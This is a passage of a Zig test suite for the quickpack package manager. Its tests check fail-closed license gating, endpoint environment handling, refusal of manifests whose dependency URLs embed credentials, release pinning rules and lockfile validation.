        var huge: std.ArrayListUnmanaged(u8) = .empty;
        defer huge.deinit(alloc);
        try huge.appendSlice(alloc, "package:\n  name: p\n# ");
        try huge.appendNTimes(alloc, 'x', 4 * 1024 * 1024 + 64);
        try huge.appendSlice(alloc, "\n  license: GPL-3.0-only\n");
        var rep = try runCase(alloc, io, &tmp, root, "m_over_4m", "quickpack.yaml", huge.items, null);
        defer rep.deinit();
        try std.testing.expect(rep.blocked);
        try std.testing.expect(std.mem.endsWith(u8, rep.block_path.?, "/quickpack.yaml"));
    }

    // 7. Invalid `.quickpack-adapted.yaml` + MIT LICENSE -> fails closed!
    {
        var rep = try runCase(alloc, io, &tmp, root, "m_adapted_bad", ".quickpack-adapted.yaml", "package:\n  name: p\n  license: \"unterminated\n", null);
        defer rep.deinit();
        try std.testing.expect(rep.blocked);
        try std.testing.expect(std.mem.endsWith(u8, rep.block_path.?, "/.quickpack-adapted.yaml"));
    }

    // 8. Non-string `package.license` (sequence) + MIT LICENSE -> fails closed!
    {
        var rep = try runCase(alloc, io, &tmp, root, "m_non_str_lic", "quickpack.yaml", "package:\n  name: p\n  license: [GPL-3.0-only]\n", null);
        defer rep.deinit();
        try std.testing.expect(rep.blocked);
        try std.testing.expect(std.mem.endsWith(u8, rep.block_path.?, "/quickpack.yaml"));
    }

    // 9. Even with `allow_unknown = true`, an unparseable manifest still blocks fail-closed!
    {
        const pol: license.LicensePolicy = .{ .allow_unknown = true };
        var rep = try runCase(alloc, io, &tmp, root, "m_allow_unknown_bad", "quickpack.yaml", "package:\n  name: p\n  bad: \"unterminated\n", &pol);
        defer rep.deinit();
        try std.testing.expect(rep.blocked);
        try std.testing.expect(std.mem.endsWith(u8, rep.block_path.?, "/quickpack.yaml"));
    }

    // 10. Wildcard `allow: ["*"]` + non-empty `deny: ["GPL-3.0-only"]` MUST still block on
    //     unparseable `quickpack.yaml`, unparseable `Cargo.toml`, and oversized `quickpack.yaml`
    //     (so a denied license cannot be hidden behind a broken manifest).
    {
        var pol_wild_deny: license.LicensePolicy = .{};
        defer pol_wild_deny.deinit(alloc);
        try pol_wild_deny.allow.append(alloc, try alloc.dupe(u8, "*"));
        try pol_wild_deny.deny.append(alloc, try alloc.dupe(u8, "GPL-3.0-only"));

        // 10a. Unparseable quickpack.yaml
        var rep_yaml = try runCase(alloc, io, &tmp, root, "m_wild_deny_yaml", "quickpack.yaml", "package:\n  name: p\n  license: GPL-3.0-only\n\tbad: [unterminated\n", &pol_wild_deny);
        defer rep_yaml.deinit();
        try std.testing.expect(rep_yaml.blocked);
        try std.testing.expect(std.mem.endsWith(u8, rep_yaml.block_path.?, "/quickpack.yaml"));

        // 10b. Unparseable Cargo.toml (multi-line string)
        var rep_cargo = try runCase(alloc, io, &tmp, root, "m_wild_deny_cargo", "Cargo.toml", "[package]\nname = \"p\"\nlicense = \"\"\"GPL-3.0-only\"\"\"\n", &pol_wild_deny);
        defer rep_cargo.deinit();
        try std.testing.expect(rep_cargo.blocked);
        try std.testing.expect(std.mem.endsWith(u8, rep_cargo.block_path.?, "/Cargo.toml"));

        // 10c. Oversized (>4 MiB) quickpack.yaml
        var huge2: std.ArrayListUnmanaged(u8) = .empty;
        defer huge2.deinit(alloc);
        try huge2.appendSlice(alloc, "package:\n  name: p\n# ");
        try huge2.appendNTimes(alloc, 'x', 4 * 1024 * 1024 + 64);
        try huge2.appendSlice(alloc, "\n  license: GPL-3.0-only\n");
        var rep_huge = try runCase(alloc, io, &tmp, root, "m_wild_deny_huge", "quickpack.yaml", huge2.items, &pol_wild_deny);
        defer rep_huge.deinit();
        try std.testing.expect(rep_huge.blocked);
        try std.testing.expect(std.mem.endsWith(u8, rep_huge.block_path.?, "/quickpack.yaml"));
    }

    // 11. D4/D5: wildcard `allow: ["*"]` does NOT waive refusals (malformed manifest);
    //     only `check: false` turns the gate off.
    {
        var pol_wild_only: license.LicensePolicy = .{};
        defer pol_wild_only.deinit(alloc);
        try pol_wild_only.allow.append(alloc, try alloc.dupe(u8, "*"));
        var rep_wild = try runCase(alloc, io, &tmp, root, "m_wild_only_refused", "quickpack.yaml", "package:\n  name: p\n  bad: \"unterminated\n", &pol_wild_only);
        defer rep_wild.deinit();
        try std.testing.expect(rep_wild.blocked);
        try std.testing.expectEqualStrings("REFUSED", rep_wild.block_spdx.?);

        const pol_off: license.LicensePolicy = .{ .check = false };
        var rep_off = try runCase(alloc, io, &tmp, root, "m_check_false_ctrl", "quickpack.yaml", "package:\n  name: p\n  bad: \"unterminated\n", &pol_off);
        defer rep_off.deinit();
        try std.testing.expect(!rep_off.blocked);
    }
}

test "quickpack.env (ENV-D3 V8): QUICKSILVER_ENDPOINT wins over inherited QPK_ENDPOINT and deleted env knobs are no-ops" {
    const alloc = std.testing.allocator;

    // V8: parent `qpk run` exports QPK_ENDPOINT, user sets QUICKSILVER_ENDPOINT;
    // the user's QUICKSILVER_ENDPOINT must win (QPK_ENDPOINT is output-only, never an input).
    {
        var probe = try recipe.detectHostProbeAlloc(alloc, null, null, .{ .endpoint = "cpu" });
        defer probe.deinit(alloc);
        try std.testing.expectEqualStrings("cpu", probe.endpoint);
    }

    // Deleted endpoint alias QUICKSILVER_BACKEND and QPK_ENDPOINT are ignored by declaration.classify
    // and recipe.detectHostProbeAlloc (EnvInput only carries kept fields; single backend decider is
    // quickdevice.resolveDevice, #826).
    {
        var decl = try declaration.classify(alloc, .{}, .{}, "");
        defer decl.deinit(alloc);
        try std.testing.expect(decl.endpoint == null);

        var probe = try recipe.detectHostProbeAlloc(alloc, null, null, .{});
        defer probe.deinit(alloc);
        if (@import("builtin").os.tag == .macos) {
            try std.testing.expectEqualStrings("metal", probe.endpoint);
        } else {
            try std.testing.expect(probe.endpoint.len > 0);
        }
    }

    // Deleted device alias QUICKSILVER_DEVICE, qpk's second QUICKDEVICE_FILE read, and all
    // 9 probe-override variables are silent no-ops (EnvInput only carries kept fields).
    {
        var probe = try recipe.detectHostProbeWithIoAlloc(alloc, std.testing.io, null, null, .{});
        defer probe.deinit(alloc);
        try std.testing.expect(probe.profile_path == null);
        if (probe.device) |d| {
            try std.testing.expect(!std.mem.eql(u8, d, "stale-device"));
            try std.testing.expect(!std.mem.eql(u8, d, "should-not-load"));
        }
        if (probe.driver_version) |dv| try std.testing.expect(!std.mem.eql(u8, dv, "99.0"));
        if (probe.runtime_abi) |ra| try std.testing.expect(!std.mem.eql(u8, ra, "qs-99"));
        for (probe.features.items) |f| try std.testing.expect(!std.mem.eql(u8, f, "tuned"));
        try std.testing.expectEqual(@as(usize, 0), probe.tags.items.len);
    }

    // Device profile `overrides:` key QUICKSILVER_BACKEND is no longer treated as an
    // endpoint override; QUICKSILVER_ENDPOINT still is (`QPK_ENDPOINT` is refused as
    // a reserved output key; tested below).
    {
        var probe: recipe.OwnedHostProbe = .{ .endpoint = try alloc.dupe(u8, "metal") };
        defer probe.deinit(alloc);
        try recipe.parseDeviceProfileYaml(alloc,
            \\schema_version: 1
            \\endpoints: [metal, cuda]
            \\overrides:
            \\  QUICKSILVER_BACKEND: cuda
            \\
        , &probe, true);
        try std.testing.expectEqualStrings("metal", probe.endpoint);
    }
    {
        var probe: recipe.OwnedHostProbe = .{ .endpoint = try alloc.dupe(u8, "metal") };
        defer probe.deinit(alloc);
        try recipe.parseDeviceProfileYaml(alloc,
            \\schema_version: 1
            \\endpoints: [metal, cuda]
            \\overrides:
            \\  QUICKSILVER_ENDPOINT: cuda
            \\
        , &probe, true);
        try std.testing.expectEqualStrings("cuda", probe.endpoint);
    }
}

test "a manifest with a login in an address is refused, whatever key holds it" {
    const a = std.testing.allocator;
    const head = "package:\n  name: demo\nlibs:\n  dep:";
    for ([_]struct { text: []const u8, line: usize }{
        .{ .text = head ++ " https://key@host/a.tar.gz\n", .line = 4 },
        .{ .text = head ++ " git+ssh://git:key@host/a.git@v1\n", .line = 4 },
        .{ .text = head ++ "\n    source: git+https://me:key@host/a.git@v1\n", .line = 5 },
        .{ .text = head ++ "\n    source: HTTPS://key@host/a\n", .line = 5 },
        .{ .text = head ++ "\n    source: git\n    url: https://user@github.com/o/r.git\n", .line = 6 },
        .{ .text = head ++ "\n    repo: https://key@github.com/o/r\n", .line = 5 },
        .{ .text = head ++ "\n    path: https://key@host/a\n", .line = 5 },
        .{ .text = head ++ "\n    url: https://key@host/a\n    unknown: 1\n", .line = 5 },
    }) |case| {
        errdefer std.debug.print("case: {s}\n", .{case.text});
        var where: qsyaml.Diagnostic = .{};
        try std.testing.expectError(error.AddressHoldsLogin, manifest.Manifest.parseFromYamlAt(a, case.text, &where));
        try std.testing.expectEqual(case.line, where.line);
    }
    for ([_][]const u8{
        "extra_deps:\n  dep: https://key@host/a.tar.gz\n",
        "extra_deps:\n  dep:\n    source: git\n    url: https://key@host/a.git\n    rev: v1\n",
    }) |text| {
        errdefer std.debug.print("case: {s}\n", .{text});
        try std.testing.expectError(error.AddressHoldsLogin, adapter.AdapterOverlay.parseFromYaml(a, text));
    }
    var legal = try manifest.Manifest.parseFromYaml(a, head ++ "\n    source: git\n    url: ssh://git@host/a.git\n    rev: v1\n");
    legal.deinit();
}

test "quickpack.release: 35-case matrix and 17 oracle extras via releaseInputError" {
    const alloc = std.testing.allocator;
    const Case = struct { id: []const u8, expect_accept: bool, text: []const u8 };
    const cases = [_]Case{
        .{ .id = "U01", .expect_accept = false, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nlibs:\n  quickbatch:\n    source: git\n    url: https://github.com/quicksilver-ai/quicksilver.git\n    rev: \"main\"\n" },
        .{ .id = "U02", .expect_accept = false, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nlibs:\n  quickbatch:\n    source: git\n    url: http://github.com/quicksilver-ai/quicksilver\n    rev: \"main\"\n" },
        .{ .id = "U03", .expect_accept = false, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nlibs:\n  quickbatch:\n    source: git\n    url: ssh://git@github.com/quicksilver-ai/quicksilver.git\n    rev: \"main\"\n" },
        .{ .id = "U04", .expect_accept = false, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nlibs:\n  quickbatch:\n    source: git\n    url: git@github.com:quicksilver-ai/quicksilver.git\n    rev: \"main\"\n" },
        .{ .id = "U05", .expect_accept = false, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nlibs:\n  quickbatch:\n    source: git\n    url: https://github.com/quicksilver-ai/quicksilver.git/\n    rev: \"main\"\n" },
        .{ .id = "U06", .expect_accept = false, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nlibs:\n  quickbatch:\n    source: git\n    url: https://github.com/Quicksilver-AI/QuickSilver\n    rev: \"main\"\n" },
        .{ .id = "U08", .expect_accept = false, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nlibs:\n  quickbatch:\n    source: git\n    url: https://github.com:443/quicksilver-ai/quicksilver.git\n    rev: \"main\"\n" },
        .{ .id = "U09", .expect_accept = false, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nlibs:\n  quickbatch:\n    source: git\n    url: ssh://git@ssh.github.com:443/quicksilver-ai/quicksilver.git\n    rev: \"main\"\n" },
        .{ .id = "U10", .expect_accept = false, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nlibs:\n  quickbatch:\n    source: git\n    url: https://www.github.com/quicksilver-ai/quicksilver.git\n    rev: \"main\"\n" },
        .{ .id = "U11", .expect_accept = false, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nlibs:\n  quickbatch:\n    source: git\n    url: git://github.com/quicksilver-ai/quicksilver.git\n    rev: \"main\"\n" },
        .{ .id = "U12", .expect_accept = false, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nlibs:\n  quickbatch:\n    source: git\n    url: ssh://git@github.com:22/quicksilver-ai/quicksilver.git\n    rev: \"main\"\n" },
        .{ .id = "U13", .expect_accept = false, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nlibs:\n  quickbatch:\n    source: git\n    url: https://GitHub.com/quicksilver-ai/quicksilver\n    rev: \"main\"\n" },
        .{ .id = "U14", .expect_accept = false, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nlibs:\n  quickbatch:\n    source: git\n    url: ssh://git@github.com/quicksilver-ai/quicksilver/\n    rev: \"main\"\n" },
        .{ .id = "U15", .expect_accept = false, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nlibs:\n  quickbatch:\n    source: git\n    url: https://github.com/quicksilver-ai/quicksilver.git\n" },
        .{ .id = "S01", .expect_accept = false, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nlibs:\n  quickbatch: \"git+https://github.com/quicksilver-ai/quicksilver.git@main\"\n" },
        .{ .id = "S02", .expect_accept = false, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nlibs:\n  quickbatch: \"git+ssh://git@github.com/quicksilver-ai/quicksilver.git@main\"\n" },
        .{ .id = "S03", .expect_accept = false, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nlibs:\n  quickbatch: \"git+git@github.com:quicksilver-ai/quicksilver.git@main\"\n" },
        .{ .id = "S04", .expect_accept = false, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nlibs:\n  quickbatch: \"git+ssh://git@ssh.github.com:443/quicksilver-ai/quicksilver.git@main\"\n" },
        .{ .id = "S05", .expect_accept = false, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nlibs:\n  quickbatch: \"git+https://www.github.com/quicksilver-ai/quicksilver.git@main\"\n" },
        .{ .id = "S06", .expect_accept = false, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nlibs:\n  quickbatch: \"git+https://github.com/quicksilver-ai/quicksilver.git\"\n" },
        .{ .id = "S07", .expect_accept = false, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nlibs:\n  quickbatch: \"github:quicksilver-ai/quicksilver@main\"\n" },
        .{ .id = "S08", .expect_accept = false, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nlibs:\n  quickbatch: \"github:Quicksilver-AI/quicksilver@develop\"\n" },
        .{ .id = "S09", .expect_accept = false, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nlibs:\n  quickbatch: \"github:quicksilver-ai/quicksilver\"\n" },
        .{ .id = "S10", .expect_accept = false, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nlibs:\n  quickbatch: \"git:https://github.com/quicksilver-ai/quicksilver.git/@main\"\n" },
        .{ .id = "R01", .expect_accept = false, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nlibs:\n  quickbatch:\n    source: github\n    repo: quicksilver-ai/quicksilver\n    rev: \"main\"\n" },
        .{ .id = "R02", .expect_accept = false, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nlibs:\n  quickbatch:\n    source: github\n    repo: Quicksilver-AI/QuickSilver.git\n    rev: \"main\"\n" },
        .{ .id = "F01", .expect_accept = false, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nlibs:\n  quickbatch:\n    source: git\n    url: https://github.com/quicksilver-ai/quicksilver.git\n    rev: \"develop\"\n" },
        .{ .id = "F02", .expect_accept = false, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nlibs:\n  quickbatch:\n    source: git\n    url: https://github.com/quicksilver-ai/quicksilver.git\n    rev: \"v0.1.0\"\n" },
        .{ .id = "F03", .expect_accept = false, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nlibs:\n  quickbatch:\n    source: git\n    url: https://github.com/quicksilver-ai/quicksilver.git\n    rev: \"^0.1.0\"\n" },
        .{ .id = "F04", .expect_accept = false, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nlibs:\n  quickbatch:\n    source: git\n    url: https://github.com/quicksilver-ai/quicksilver.git\n    tag: \"v0.1.0\"\n" },
        .{ .id = "F05", .expect_accept = true, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nlibs:\n  quickbatch:\n    source: git\n    url: https://github.com/quicksilver-ai/quicksilver.git\n    version: \"^0.1\"\n" },
        .{ .id = "F06", .expect_accept = false, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nlibs:\n  quickbatch:\n    source: git\n    url: https://github.com/quicksilver-ai/quicksilver.git\n    rev: \"abc1234\"\n" },
        .{ .id = "F07", .expect_accept = false, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nlibs:\n  quickbatch:\n    source: git\n    url: https://github.com/quicksilver-ai/quicksilver.git\n    rev: \"refs/heads/main\"\n" },
        .{ .id = "P01", .expect_accept = true, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nlibs:\n  quickbatch:\n    source: git\n    url: https://github.com/quicksilver-ai/quicksilver.git\n    rev: \"5576a7e4a1b0c6f0d9e8f7a6b5c4d3e2f1a0b9c8\"\n" },
        .{ .id = "P02", .expect_accept = true, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nlibs:\n  quickbatch:\n    source: git\n    url: ssh://git@ssh.github.com:443/quicksilver-ai/quicksilver.git\n    rev: \"5576a7e4a1b0c6f0d9e8f7a6b5c4d3e2f1a0b9c8\"\n" },
        .{ .id = "X01", .expect_accept = false, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nbackends:\n  quickbatch: \"backend:cuda\"\n" },
        .{ .id = "X02", .expect_accept = true, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nbackends:\n  quickbatch: \"backend:cuda@19ced5edd7dd655f4aa33b7bbeadd1a8863790a9\"\n" },
        .{ .id = "X03", .expect_accept = false, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nlibs:\n  quickbatch: \"hf://org/model\"\n" },
        .{ .id = "X04", .expect_accept = true, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nlibs:\n  quickbatch: \"hf://org/model@5576a7e4a1b0c6f0d9e8f7a6b5c4d3e2f1a0b9c8\"\n" },
        .{ .id = "X05", .expect_accept = false, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nlibs:\n  quickbatch:\n    source: git\n    url: https://github.com/quicksilver-ai/quicksilver.git\n    version: \"*\"\n" },
        .{ .id = "X06", .expect_accept = false, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nlibs:\n  quickbatch:\n    source: git\n    url: https://github.com/quicksilver-ai/quicksilver.git\n    version: \">=0.1.0\"\n" },
        .{ .id = "X07", .expect_accept = false, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nlibs:\n  quickbatch:\n    source: git\n    url: https://github.com/quicksilver-ai/quicksilver.git\n    version: \"^0.1.0 || >=2.0.0\"\n" },
        .{ .id = "X08", .expect_accept = true, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nlibs:\n  quickbatch:\n    source: git\n    url: https://github.com/quicksilver-ai/quicksilver.git\n    version: \"0.1.0\"\n" },
        .{ .id = "X09", .expect_accept = true, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nlibs:\n  quickbatch:\n    source: git\n    url: https://github.com/quicksilver-ai/quicksilver.git\n    version: \"1.x\"\n" },
        .{ .id = "X10", .expect_accept = true, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nlibs:\n  quickbatch:\n    source: github\n    repo: davidtai/turbonax\n    rev: \"9392872688c4f6f79f021165c8f8227e6983b8bc\"\n" },
        .{ .id = "X11", .expect_accept = false, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nlibs:\n  quickbatch:\n    source: github\n    repo: davidtai/turbonax\n    rev: \"main\"\n" },
        .{ .id = "X12", .expect_accept = true, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nlibs:\n  quickbatch: \"git+https://github.com/quicksilver-ai/quicksilver.git@^0.1.0\"\n" },
        .{ .id = "X13", .expect_accept = true, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nlibs:\n  quickbatch: \"github:quicksilver-ai/quicksilver@5576a7e4a1b0c6f0d9e8f7a6b5c4d3e2f1a0b9c8\"\n" },
        .{ .id = "X14", .expect_accept = false, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nlibs:\n  quickbatch: \"path:../quickbatch\"\n" },
        .{ .id = "X15", .expect_accept = true, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nlibs:\n  quickbatch:\n    source: github\n    repo: quicksilver-ai/quicksilver\n    version: \"^0.1.0\"\n" },
        .{ .id = "X16", .expect_accept = false, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nlibs:\n  quickbatch: \"https://example.com/a.tar.gz\"\n" },
        .{ .id = "X17", .expect_accept = true, .text = "package:\n  name: demo\n  version: 0.1.0\n  license: Apache-2.0\nlibs:\n  quickbatch: \"https://example.com/a.tar.gz#sha256=aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa\"\n" },
    };

    for (cases) |c| {
        var m = try manifest.Manifest.parseFromYaml(alloc, c.text);
        defer m.deinit();
        try std.testing.expectEqual(@as(usize, 1), m.deps.items.len);
        const err_msg = fetcher.releaseInputError(alloc, &m.deps.items[0]);
        if (c.expect_accept) {
            if (err_msg) |why| {
                std.debug.print("case {s} unexpectedly refused: {s}\n", .{ c.id, why });
                return error.TestUnexpectedResult;
            }
        } else {
            if (err_msg == null) {
                std.debug.print("case {s} unexpectedly accepted\n", .{c.id});
                return error.TestUnexpectedResult;
            }
        }
    }

    // Decision 10 (M25): version + rev together is refused at manifest parse time.
    {
        try std.testing.expectError(
            error.ConflictingRevision,
            manifest.Manifest.parseFromYaml(alloc,
                \\package:
                \\  name: demo
                \\  version: 0.1.0
                \\libs:
                \\  quickbatch:
                \\    source: github
                \\    repo: quicksilver-ai/quicksilver
                \\    version: "^0.1.0"
                \\    rev: "5576a7e4a1b0c6f0d9e8f7a6b5c4d3e2f1a0b9c8"
                \\
            ),
        );
    }

    // Overriding backend:cuda shorthand with explicit version or SHA clears ref_from_default.
    {
        var m_ov = try manifest.Manifest.parseFromYaml(alloc,
            \\package:
            \\  name: demo
            \\  version: 0.1.0
            \\backends:
            \\  quickcuda:
            \\    source: "backend:cuda"
            \\    rev: "19ced5edd7dd655f4aa33b7bbeadd1a8863790a9"
            \\
        );
        defer m_ov.deinit();
        try std.testing.expect(!m_ov.deps.items[0].ref_from_default);
        try std.testing.expect(fetcher.releaseInputError(alloc, &m_ov.deps.items[0]) == null);
    }

    // Explicit package.name, package.version, unsafe name, and publish: false.
    {
        var m_missing = try manifest.Manifest.parseFromYaml(alloc, "libs:\n  a: \"path:../a\"\n");
        defer m_missing.deinit();
        try std.testing.expect(!m_missing.has_package_section);
        try std.testing.expect(!m_missing.has_explicit_name);
        try std.testing.expect(!m_missing.has_explicit_version);

        try std.testing.expectError(error.InvalidName, manifest.Manifest.parseFromYaml(alloc, "package:\n  name: bad/name\n  version: 0.1.0\n"));

        var m_priv = try manifest.Manifest.parseFromYaml(alloc, "package:\n  name: ws\n  version: 0.1.0\n  publish: false\n");
        defer m_priv.deinit();
        try std.testing.expect(!m_priv.publishable);
    }
}

test "quickpack.release: validatePublishLock enforces pin, manifest match, and non-endpoint coverage" {
    const alloc = std.testing.allocator;
    const sha = "5576a7e4a1b0c6f0d9e8f7a6b5c4d3e2f1a0b9c8";
    const tree = "sha256-tree-v2:aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa";
    var m = try manifest.Manifest.parseFromYaml(alloc,
        \\package:
        \\  name: demo
        \\  version: 0.1.0
        \\  license: Apache-2.0
        \\libs:
        \\  core:
        \\    source: github
        \\    repo: quicksilver-ai/quicksilver
        \\    subdir: packages/quickbatch
        \\    version: "^0.1.0"
        \\backends:
        \\  optmetal:
        \\    source: github
        \\    repo: quicksilver-ai/quicksilver
        \\    subdir: packages/backends/quickmetal
        \\    version: "^0.1.0"
        \\    endpoints: [metal]
        \\
    );
    defer m.deinit();

    // Valid v4 lock covering non-endpoint dep `core`, omitting endpoint-only `optmetal` -> accepted.
    const core_base = try manifest.baseIdentitySha256(alloc, m.findDepConst("core").?);
    defer alloc.free(core_base);
    const res_hex = "0000000000000000000000000000000000000000000000000000000000000000";
    const valid_lock_yaml = try std.fmt.allocPrint(alloc,
        \\version: 4
        \\sections:
        \\  metal/macos/arm64:
        \\    backend: metal
        \\    os: macos
        \\    arch: arm64
        \\    resolution: "{s}"
        \\    packages:
        \\      core:
        \\        kind: libs
        \\        source: github
        \\        subdir: packages/quickbatch
        \\        resolved: git+https://github.com/quicksilver-ai/quicksilver.git
        \\        base_identity_sha256: "{s}"
        \\        commit: {s}
        \\        install_path: .quickpack/libs/core
        \\        sha256: {s}
        \\        edges:
        \\          - from: "root:demo"
        \\            want: "^0.1.0"
        \\            tag: "quickbatch@0.1.2"
        \\
    , .{ res_hex, core_base, sha, tree });
    defer alloc.free(valid_lock_yaml);
    var lf_ok = try manifest.Lockfile.decodeForReader(alloc, valid_lock_yaml);
    defer lf_ok.deinit();
    try fetcher.validatePublishLock(alloc, &m, &lf_ok);

    // Branch commit in lock -> refused.
    const branch_lock_yaml = try std.fmt.allocPrint(alloc,
        \\version: 4
        \\sections:
        \\  metal/macos/arm64:
        \\    backend: metal
        \\    os: macos
        \\    arch: arm64
        \\    resolution: "{s}"
        \\    packages:
        \\      core:
        \\        kind: libs
        \\        source: github
        \\        subdir: packages/quickbatch
        \\        resolved: git+https://github.com/quicksilver-ai/quicksilver.git
        \\        base_identity_sha256: "{s}"
        \\        commit: main
        \\        install_path: .quickpack/libs/core
        \\        sha256: {s}
        \\        edges:
        \\          - from: "root:demo"
        \\            want: "^0.1.0"
        \\            tag: "quickbatch@0.1.2"
        \\
    , .{ res_hex, core_base, tree });
    defer alloc.free(branch_lock_yaml);
    // Strict v4 lock parse refuses branch commit immediately; in-memory defense-in-depth also refuses.
    try std.testing.expectError(error.InvalidLockfile, manifest.Lockfile.decodeForReader(alloc, branch_lock_yaml));
    var lf_branch = try lf_ok.clone(alloc);
    defer lf_branch.deinit();
    if (lf_branch.sections.items[0].entries.items[0].commit) |old_c| alloc.free(old_c);
    lf_branch.sections.items[0].entries.items[0].commit = try alloc.dupe(u8, "main");
    try std.testing.expectError(fetcher.FetchError.UnpinnedDependency, fetcher.validatePublishLock(alloc, &m, &lf_branch));

    // Valid full-SHA lock entry whose subdir differs from manifest dep -> refused (bindEdgeReplay).
    const mismatch_lock_yaml = try std.fmt.allocPrint(alloc,
        \\version: 4
        \\sections:
        \\  metal/macos/arm64:
        \\    backend: metal
        \\    os: macos
        \\    arch: arm64
        \\    resolution: "{s}"
        \\    packages:
        \\      core:
        \\        kind: libs
        \\        source: github
        \\        subdir: packages/other
        \\        resolved: git+https://github.com/quicksilver-ai/quicksilver.git
        \\        base_identity_sha256: "{s}"
        \\        commit: {s}
        \\        install_path: .quickpack/libs/core
        \\        sha256: {s}
        \\        edges:
        \\          - from: "root:demo"
        \\            want: "^0.1.0"
        \\            tag: "quickbatch@0.1.2"
        \\
    , .{ res_hex, core_base, sha, tree });
    defer alloc.free(mismatch_lock_yaml);
    var lf_mismatch = try manifest.Lockfile.decodeForReader(alloc, mismatch_lock_yaml);
    defer lf_mismatch.deinit();
    try std.testing.expectError(fetcher.FetchError.UnpinnedDependency, fetcher.validatePublishLock(alloc, &m, &lf_mismatch));

    // Transitive lock entry not in manifest with a branch commit -> refused at parse time
    // and by in-memory `validatePublishLock` (`validateLockedPin`).
    const trans_branch_yaml = try std.fmt.allocPrint(alloc,
        \\version: 4
        \\sections:
        \\  metal/macos/arm64:
        \\    backend: metal
        \\    os: macos
        \\    arch: arm64
        \\    resolution: "{s}"
        \\    packages:
        \\      core:
        \\        kind: libs
        \\        source: github
        \\        subdir: packages/quickbatch
        \\        resolved: git+https://github.com/quicksilver-ai/quicksilver.git
        \\        base_identity_sha256: "{s}"
        \\        commit: {s}
        \\        install_path: .quickpack/libs/core
        \\        sha256: {s}
        \\        edges:
        \\          - from: "root:demo"
        \\            want: "^0.1.0"
        \\            tag: "quickbatch@0.1.2"
        \\      extra:
        \\        kind: libs
        \\        source: github
        \\        resolved: git+https://github.com/quicksilver-ai/quicksilver.git
        \\        base_identity_sha256: "{s}"
        \\        commit: main
        \\        install_path: .quickpack/libs/extra
        \\        sha256: {s}
        \\        edges:
        \\          - from: core
        \\            want: "^0.1.0"
        \\            tag: "v0.1.0"
        \\
    , .{ res_hex, core_base, sha, tree, core_base, tree });
    defer alloc.free(trans_branch_yaml);
    try std.testing.expectError(error.InvalidLockfile, manifest.Lockfile.decodeForReader(alloc, trans_branch_yaml));
    const trans_valid_yaml = try std.fmt.allocPrint(alloc,
        \\version: 4
        \\sections:
        \\  metal/macos/arm64:
        \\    backend: metal
        \\    os: macos
        \\    arch: arm64
        \\    resolution: "{s}"
        \\    packages:
        \\      core:
        \\        kind: libs
        \\        source: github
        \\        subdir: packages/quickbatch
        \\        resolved: git+https://github.com/quicksilver-ai/quicksilver.git
        \\        base_identity_sha256: "{s}"
        \\        commit: {s}
        \\        install_path: .quickpack/libs/core
